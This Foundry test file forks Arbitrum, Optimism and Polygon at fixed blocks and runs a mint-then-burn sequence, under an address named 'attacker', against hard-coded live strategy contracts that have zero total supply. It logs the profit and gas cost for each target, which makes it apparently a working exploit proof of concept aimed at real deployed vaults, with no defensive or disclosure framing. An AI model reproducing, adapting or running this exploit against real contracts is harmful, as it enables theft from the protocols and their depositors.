// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";

interface IERC20d { function balanceOf(address) external view returns(uint256); function approve(address,uint256) external returns(bool); function decimals() external view returns(uint8); }

contract ArbitrumFresh is Test {
  struct T { address strat; address t0; address t1; }
  T[7] targets;
  function setUp() public { vm.createSelectFork("https://arb1.arbitrum.io/rpc", 537927916); }
  function test_all7() public {
    emit log_named_uint("block", block.number);
    targets[0]=T(0x96daee2755cB2C22AB512c86235BdBaC65b68f50,0xDA10009cBd5D07dd0CeCc66161FC93D7c9000da1,0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8);
    targets[1]=T(0x12a49F8D6C2E0Db118e3d008a2c30267df820E85,0xDA10009cBd5D07dd0CeCc66161FC93D7c9000da1,0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9);
    targets[2]=T(0xa41aB045b4532a2509F35FB1Ac56Dac713A11915,0x82aF49447D8a07e3bd95BD0d56f35241523fBab1,0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8);
    targets[3]=T(0xbAbBe79fe3b788df917D1393c799eAB9303eEb3b,0x2f2a2543B76A4166549F7aaB2e75Bef0aefC5B0f,0x82aF49447D8a07e3bd95BD0d56f35241523fBab1);
    targets[4]=T(0xa041d84BfF81E74f8a0201a86dA2F515B66FC22B,0x82aF49447D8a07e3bd95BD0d56f35241523fBab1,0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8);
    targets[5]=T(0xfF3c220d9F487A850422375243Fce007860F6dB2,0x82aF49447D8a07e3bd95BD0d56f35241523fBab1,0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8);
    targets[6]=T(0x871BE605412eC23C5bAeF983eCb38325Ab65F6f9,0x82aF49447D8a07e3bd95BD0d56f35241523fBab1,0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8);
    address attacker=address(0xBEEF);
    uint256 gasStart=gasleft();
    for(uint256 k=0;k<7;k++){
      T memory t=targets[k];
      (bool okTs,bytes memory tsb)=t.strat.staticcall(abi.encodeWithSelector(bytes4(0x18160ddd)));
      require(okTs,"ts");
      uint256 ts0=abi.decode(tsb,(uint256));
      require(ts0==0,"ts!=0");
      uint8 d0=IERC20d(t.t0).decimals(); uint8 d1=IERC20d(t.t1).decimals();
      uint256 dep0=10**uint256(d0)/10000; uint256 dep1=10**uint256(d1)/10000;
      if(dep0==0)dep0=1; if(dep1==0)dep1=1;
      deal(t.t0,attacker,dep0); deal(t.t1,attacker,dep1);
      uint256 s0=IERC20d(t.t0).balanceOf(attacker); uint256 s1=IERC20d(t.t1).balanceOf(attacker);
      vm.startPrank(attacker);
      IERC20d(t.t0).approve(t.strat,type(uint256).max); IERC20d(t.t1).approve(t.strat,type(uint256).max);
      (bool ok,)=t.strat.call(abi.encodeWithSelector(bytes4(0xae3dfa28),dep0,dep1,uint256(0),uint256(0),uint256(0)));
      require(ok,"mint");
      (bool okS,bytes memory sb)=t.strat.staticcall(abi.encodeWithSelector(bytes4(0x70a08231),attacker));
      uint256 shares=abi.decode(sb,(uint256)); require(shares>0,"shares");
      (bool ok2,)=t.strat.call(abi.encodeWithSelector(bytes4(0x05a10028),shares,uint256(0),uint256(0)));
      require(ok2,"burn");
      vm.stopPrank();
      uint256 e0=IERC20d(t.t0).balanceOf(attacker); uint256 e1=IERC20d(t.t1).balanceOf(attacker);
      uint256 p0=e0>s0?e0-s0:0; uint256 p1=e1>s1?e1-s1:0;
      emit log_named_uint("idx",k); emit log_named_uint("profit0",p0); emit log_named_uint("profit1",p1);
    }
    emit log_named_uint("gas_all7", gasStart-gasleft());
  }
}

contract OptimismFresh is Test {
  function setUp() public { vm.createSelectFork("https://mainnet.optimism.io", 161500450); }
  function test_one() public {
    address strat=0x4F2c58d6d93D480887Dc4307e883Dd64FCdEa395;
    address t0=0x7F5c764cBc14f9669B88837ca1490cCa17c31607; address t1=0xDA10009cBd5D07dd0CeCc66161FC93D7c9000da1;
    emit log_named_uint("block",block.number);
    (bool okTs,bytes memory tsb)=strat.staticcall(abi.encodeWithSelector(bytes4(0x18160ddd)));
    uint256 ts0=abi.decode(tsb,(uint256)); emit log_named_uint("ts",ts0); require(ts0==0,"ts");
    address attacker=address(0xBEEF);
    uint256 dep0=50000; uint256 dep1=50000000000000000;
    deal(t0,attacker,dep0); deal(t1,attacker,dep1);
    uint256 s0=IERC20d(t0).balanceOf(attacker); uint256 s1=IERC20d(t1).balanceOf(attacker);
    uint256 g=gasleft();
    vm.startPrank(attacker);
    IERC20d(t0).approve(strat,type(uint256).max); IERC20d(t1).approve(strat,type(uint256).max);
    (bool ok,)=strat.call(abi.encodeWithSelector(bytes4(0xae3dfa28),dep0,dep1,uint256(0),uint256(0),uint256(0))); require(ok,"mint");
    (bool okS,bytes memory sb)=strat.staticcall(abi.encodeWithSelector(bytes4(0x70a08231),attacker));
    uint256 shares=abi.decode(sb,(uint256)); require(shares>0,"shares");
    (bool ok2,)=strat.call(abi.encodeWithSelector(bytes4(0x05a10028),shares,uint256(0),uint256(0))); require(ok2,"burn");
    vm.stopPrank();
    uint256 e0=IERC20d(t0).balanceOf(attacker); uint256 e1=IERC20d(t1).balanceOf(attacker);
    emit log_named_int("profit0",int256(e0)-int256(s0)); emit log_named_int("profit1",int256(e1)-int256(s1));
    emit log_named_uint("gas", g-gasleft());
  }
}

contract PolygonFresh is Test {
  function setUp() public { vm.createSelectFork("https://polygon.drpc.org", 99929461); }
  function test_one() public {
    address strat=0x3FCA3c87C7F6D3Ef209dC4D0b9217dAf76AF5F83;
    address t0=0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174; address t1=0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619;
    emit log_named_uint("block",block.number);
    (bool okTs,bytes memory tsb)=strat.staticcall(abi.encodeWithSelector(bytes4(0x18160ddd)));
    uint256 ts0=abi.decode(tsb,(uint256)); emit log_named_uint("ts",ts0); require(ts0==0,"ts");
    address attacker=address(0xBEEF);
    uint256 dep0=20000; uint256 dep1=7700000000000;
    deal(t0,attacker,dep0); deal(t1,attacker,dep1);
    uint256 s0=IERC20d(t0).balanceOf(attacker); uint256 s1=IERC20d(t1).balanceOf(attacker);
    uint256 g=gasleft();
    vm.startPrank(attacker);
    IERC20d(t0).approve(strat,type(uint256).max); IERC20d(t1).approve(strat,type(uint256).max);
    (bool ok,)=strat.call(abi.encodeWithSelector(bytes4(0xae3dfa28),dep0,dep1,uint256(0),uint256(0),uint256(0))); require(ok,"mint");
    (bool okS,bytes memory sb)=strat.staticcall(abi.encodeWithSelector(bytes4(0x70a08231),attacker));
    uint256 shares=abi.decode(sb,(uint256)); require(shares>0,"shares");
    (bool ok2,)=strat.call(abi.encodeWithSelector(bytes4(0x05a10028),shares,uint256(0),uint256(0))); require(ok2,"burn");
    vm.stopPrank();
    uint256 e0=IERC20d(t0).balanceOf(attacker); uint256 e1=IERC20d(t1).balanceOf(attacker);
    emit log_named_int("profit0",int256(e0)-int256(s0)); emit log_named_int("profit1",int256(e1)-int256(s1));
    emit log_named_uint("gas", g-gasleft());
  }
}
